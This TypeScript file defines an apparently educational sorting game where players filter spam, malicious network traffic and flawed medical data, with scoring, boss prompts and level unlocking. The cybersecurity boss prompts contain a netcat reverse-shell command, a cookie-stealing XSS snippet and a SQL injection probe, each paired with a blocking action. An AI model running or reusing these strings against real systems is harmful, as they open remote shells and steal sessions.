export type MissionId = 'spam-detector' | 'cyber-guard' | 'medical-ai';

export type TokenKind = 'clean' | 'toxic';

export interface TokenTemplate {
	label: string;
	kind: TokenKind;
	category: string;
}

export interface BossPrompt {
	prompt: string;
	expectedAction: string;
}

export interface MissionConfig {
	id: MissionId;
	name: string;
	subtitle: string;
	difficulty: 'Standard' | 'Elevated' | 'Critical';
	spawnIntervalMs: number;
	tokenSpeedPctPerSec: number;
	baseLanes: number;
	maxLanes: number;
	bossName: string;
	cleanTokens: TokenTemplate[];
	toxicTokens: TokenTemplate[];
	bossPrompts: BossPrompt[];
}

export interface ConveyorToken {
	id: number;
	label: string;
	kind: TokenKind;
	category: string;
	templateIndex?: number;
	lane: number;
	/** Horizontal progress along the belt: 0 (left spawn) -> 100 (AI Core hopper) */
	xPct: number;
	speedPctPerSec: number;
}

export interface ConveyorStats {
	correctCount: number;
	mistakeCount: number;
	score: number;
	streak: number;
	maxStreak: number;
}

export interface MissionBestRecord {
	bestScore: number;
	bestAccuracy: number;
	bossDefeated: boolean;
}

export type ConveyorAiStatsMap = Partial<Record<MissionId, MissionBestRecord>>;

export const CONVEYOR_DURATION_SEC = 45;
export const BOSS_ACCURACY_THRESHOLD = 85;
export const LANE_COUNT = 3;
export const MAX_LANE_COUNT = 6;
export const BOSS_VICTORY_BONUS = 1500;

export const MISSIONS: MissionConfig[] = [
	{
		id: 'spam-detector',
		name: 'Spam Detector AI',
		subtitle: 'Filter phishing & crypto scams out of legitimate inbox traffic.',
		difficulty: 'Standard',
		spawnIntervalMs: 1100,
		tokenSpeedPctPerSec: 21,
		baseLanes: 3,
		maxLanes: 4,
		bossName: 'PhishNet Overlord',
		cleanTokens: [
			{ label: 'Order Receipt', kind: 'clean', category: 'Transactional' },
			{ label: 'Team Standup', kind: 'clean', category: 'Internal' },
			{ label: 'Verified Invoice', kind: 'clean', category: 'Finance' },
			{ label: 'Flight Itinerary', kind: 'clean', category: 'Travel' },
			{ label: 'Password Reset', kind: 'clean', category: 'Auth' },
			{ label: 'Weekly Digest', kind: 'clean', category: 'Newsletter' }
		],
		toxicTokens: [
			{ label: 'Free Crypto!!!', kind: 'toxic', category: 'Scam' },
			{ label: 'Claim $5000 Now', kind: 'toxic', category: 'Phishing' },
			{ label: 'Urgent Wire Transfer', kind: 'toxic', category: 'Fraud' },
			{ label: 'Hot Singles Nearby', kind: 'toxic', category: 'Spam' },
			{ label: 'Click_Me_Win.exe', kind: 'toxic', category: 'Malware' },
			{ label: 'Account Suspended!!', kind: 'toxic', category: 'Spoof' }
		],
		bossPrompts: [
			{ prompt: 'Incoming: "Free Crypto!!! Send 1 ETH"', expectedAction: 'Quarantine Spam' },
			{ prompt: 'Incoming: "Verified Invoice #4092"', expectedAction: 'Deliver to Inbox' },
			{ prompt: 'Incoming: "Click_Me_Win.exe attached"', expectedAction: 'Block Payload' },
			{ prompt: 'Incoming: "Team Standup Notes"', expectedAction: 'Deliver to Inbox' },
			{ prompt: 'Incoming: "Urgent Wire Transfer"', expectedAction: 'Flag Phishing' }
		]
	},
	{
		id: 'cyber-guard',
		name: 'Cybersecurity Guard AI',
		subtitle: 'Inspect live network packets and neutralize zero-day exploits.',
		difficulty: 'Elevated',
		spawnIntervalMs: 920,
		tokenSpeedPctPerSec: 25,
		baseLanes: 4,
		maxLanes: 5,
		bossName: 'Data Breach Boss',
		cleanTokens: [
			{ label: 'Verified SSL', kind: 'clean', category: 'TLS 1.3' },
			{ label: 'Clean Packet', kind: 'clean', category: 'TCP/443' },
			{ label: 'Signed JWT', kind: 'clean', category: 'Auth' },
			{ label: '2FA Handshake', kind: 'clean', category: 'MFA' },
			{ label: 'DNSSEC Valid', kind: 'clean', category: 'DNS' },
			{ label: 'Health Ping 200', kind: 'clean', category: 'HTTP' }
		],
		toxicTokens: [
			{ label: 'SQL Injection', kind: 'toxic', category: 'Exploit' },
			{ label: 'XSS <script>', kind: 'toxic', category: 'Injection' },
			{ label: 'SYN Flood', kind: 'toxic', category: 'DDoS' },
			{ label: 'Reverse Shell', kind: 'toxic', category: 'RCE' },
			{ label: 'MITM Spoof', kind: 'toxic', category: 'Tamper' },
			{ label: 'Buffer Overflow', kind: 'toxic', category: 'Memory' }
		],
		bossPrompts: [
			{ prompt: 'Probe: "SELECT * FROM users WHERE 1=1"', expectedAction: 'Drop SQLi' },
			{ prompt: 'Probe: "TLS 1.3 Verified SSL"', expectedAction: 'Allow Traffic' },
			{ prompt: 'Probe: "<script>stealCookies()</script>"', expectedAction: 'Sanitize XSS' },
			{ prompt: 'Probe: "Signed JWT + 2FA Handshake"', expectedAction: 'Grant Session' },
			{ prompt: 'Probe: "nc -e /bin/sh 10.0.0.9"', expectedAction: 'Sever Reverse Shell' }
		]
	},
	{
		id: 'medical-ai',
		name: 'Medical Diagnosis AI',
		subtitle: 'Curate clinical diagnostics while purging corrupted & biased samples.',
		difficulty: 'Critical',
		spawnIntervalMs: 800,
		tokenSpeedPctPerSec: 28,
		baseLanes: 4,
		maxLanes: 6,
		bossName: 'Artifact Drift Hydra',
		cleanTokens: [
			{ label: 'Calibrated MRI', kind: 'clean', category: 'Imaging' },
			{ label: 'Peer-Reviewed Lab', kind: 'clean', category: 'Pathology' },
			{ label: 'Vitals Telemetry', kind: 'clean', category: 'ECG' },
			{ label: 'Anonymized Chart', kind: 'clean', category: 'HIPAA' },
			{ label: 'Verified Biopsy', kind: 'clean', category: 'Oncology' },
			{ label: 'Control Cohort', kind: 'clean', category: 'Trial' }
		],
		toxicTokens: [
			{ label: 'Corrupted X-Ray', kind: 'toxic', category: 'Artifact' },
			{ label: 'Biased Cohort', kind: 'toxic', category: 'Skew' },
			{ label: 'Unlabeled Sample', kind: 'toxic', category: 'Noise' },
			{ label: 'Sensor Drift +99', kind: 'toxic', category: 'Fault' },
			{ label: 'Duplicate Record', kind: 'toxic', category: 'Leakage' },
			{ label: 'Hallucinated Note', kind: 'toxic', category: 'Corrupt' }
		],
		bossPrompts: [
			{ prompt: 'Scan: "Corrupted X-Ray (motion blur)"', expectedAction: 'Reject Sample' },
			{ prompt: 'Scan: "Calibrated MRI Slice #14"', expectedAction: 'Run Inference' },
			{ prompt: 'Scan: "Biased Cohort (n=3)"', expectedAction: 'Flag Dataset Skew' },
			{ prompt: 'Scan: "Verified Biopsy Marker"', expectedAction: 'Confirm Diagnosis' },
			{ prompt: 'Scan: "Sensor Drift +99°C"', expectedAction: 'Recalibrate Sensor' }
		]
	}
];

export function getMissionById(id: MissionId): MissionConfig {
	return MISSIONS.find((m) => m.id === id) ?? MISSIONS[0];
}

/**
 * Level 1 (index 0) is always unlocked. Each subsequent level unlocks once
 * the previous level's boss has been defeated.
 */
export function isMissionUnlocked(
	missionId: MissionId,
	savedStats: ConveyorAiStatsMap
): boolean {
	const index = MISSIONS.findIndex((m) => m.id === missionId);
	if (index <= 0) return true;
	const prevMission = MISSIONS[index - 1];
	return Boolean(savedStats[prevMission.id]?.bossDefeated);
}

export function createInitialStats(): ConveyorStats {
	return {
		correctCount: 0,
		mistakeCount: 0,
		score: 0,
		streak: 0,
		maxStreak: 0
	};
}

/**
 * Returns training accuracy percentage (0-100).
 * Defaults to 100% before any tokens are resolved so the player starts with a clean slate.
 */
export function calculateAccuracy(stats: ConveyorStats): number {
	const total = stats.correctCount + stats.mistakeCount;
	if (total === 0) return 100;
	return Math.round((stats.correctCount / total) * 100);
}

/**
 * Applies a correct or incorrect token resolution to the running stats.
 */
export function applyTokenOutcome(stats: ConveyorStats, isCorrect: boolean): ConveyorStats {
	if (isCorrect) {
		const nextStreak = stats.streak + 1;
		const streakBonus = Math.min(nextStreak - 1, 5) * 20;
		return {
			correctCount: stats.correctCount + 1,
			mistakeCount: stats.mistakeCount,
			score: stats.score + 100 + streakBonus,
			streak: nextStreak,
			maxStreak: Math.max(stats.maxStreak, nextStreak)
		};
	}

	return {
		correctCount: stats.correctCount,
		mistakeCount: stats.mistakeCount + 1,
		score: Math.max(0, stats.score - 50),
		streak: 0,
		maxStreak: stats.maxStreak
	};
}

/**
 * Computes active lane count and speed multiplier as elapsed time progresses.
 * Expands from mission.baseLanes up to mission.maxLanes (up to 6 on higher levels).
 */
export function getDynamicLevelScaling(
	mission: MissionConfig,
	elapsedSec: number = 0
): { laneCount: number; speedMultiplier: number; spawnIntervalMs: number } {
	const progress = Math.min(1, Math.max(0, elapsedSec / CONVEYOR_DURATION_SEC));
	const extraLanes = Math.floor(progress * (mission.maxLanes - mission.baseLanes + 0.99));
	const laneCount = Math.min(MAX_LANE_COUNT, mission.baseLanes + extraLanes);
	const speedMultiplier = 1 + progress * 0.35;
	const spawnIntervalMs = Math.max(480, Math.round(mission.spawnIntervalMs / (1 + progress * 0.25)));

	return { laneCount, speedMultiplier, spawnIntervalMs };
}

/**
 * Spawns a new data token on one of the active conveyor lanes.
 * Toxic probability is slightly weighted (45%) so the player stays actively engaged.
 */
export function spawnToken(
	mission: MissionConfig,
	nextId: number,
	rng: () => number = Math.random,
	activeLanes: number = mission.baseLanes,
	speedMultiplier: number = 1
): ConveyorToken {
	const isToxic = rng() < 0.45;
	const pool = isToxic ? mission.toxicTokens : mission.cleanTokens;
	const templateIndex = Math.floor(rng() * pool.length) % pool.length;
	const template = pool[templateIndex];
	const safeLanes = Math.max(1, Math.min(MAX_LANE_COUNT, activeLanes));
	const lane = Math.floor(rng() * safeLanes) % safeLanes;
	const speedVariance = 0.9 + rng() * 0.25;

	return {
		id: nextId,
		label: template.label,
		kind: template.kind,
		category: template.category,
		templateIndex,
		lane,
		xPct: 0,
		speedPctPerSec: mission.tokenSpeedPctPerSec * speedMultiplier * speedVariance
	};
}

export interface BossOutcome {
	passed: boolean;
	accuracy: number;
	bonusPoints: number;
	finalScore: number;
	failureReason: 'Overfitting' | 'Underfitting' | null;
}

/**
 * Evaluates whether the trained AI model passes the Data Breach Boss Inference Test.
 */
export function evaluateBossOutcome(stats: ConveyorStats): BossOutcome {
	const accuracy = calculateAccuracy(stats);
	const passed = accuracy >= BOSS_ACCURACY_THRESHOLD;
	const bonusPoints = passed ? BOSS_VICTORY_BONUS : 0;

	let failureReason: 'Overfitting' | 'Underfitting' | null = null;
	if (!passed) {
		failureReason = stats.correctCount < 8 ? 'Underfitting' : 'Overfitting';
	}

	return {
		passed,
		accuracy,
		bonusPoints,
		finalScore: stats.score + bonusPoints,
		failureReason
	};
}